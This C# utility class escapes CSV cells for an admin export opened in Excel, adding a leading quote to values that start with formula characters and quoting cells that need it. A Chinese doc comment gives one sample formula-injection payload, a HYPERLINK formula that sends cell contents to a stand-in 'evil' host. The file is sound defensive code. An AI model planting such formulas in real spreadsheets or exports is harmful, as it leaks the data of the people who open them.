namespace Nti.Api.Common;

/// <summary>
/// CSV 儲存格的跳脫。後台匯出的 CSV 由同仁用 Excel 開，內容卻有一部分是**公開表單訪客填的**。
/// </summary>
public static class CsvCell
{
    /// <summary>
    /// 1. 公式注入（CSV injection）：以 <c>= + - @</c>、Tab、CR 開頭的值，Excel 會當公式執行——
    ///    訪客在報價單姓名填 <c>=HYPERLINK("https://evil/?"&amp;A1,"點我")</c>，匯出後就成了外洩連結。
    ///    前面補一個 <c>'</c> 讓 Excel 當純文字（OWASP 建議做法；2026-11-27 弱點掃描）。
    /// 2. 含逗號、引號、換行時整格加引號，內部引號重複一次。
    /// </summary>
    public static string Escape(string? value)
    {
        value ??= "";
        if (value.Length > 0 && value[0] is '=' or '+' or '-' or '@' or '\t' or '\r')
            value = "'" + value;

        return value.IndexOfAny([',', '"', '\n', '\r']) >= 0
            ? $"\"{value.Replace("\"", "\"\"")}\""
            : value;
    }
}
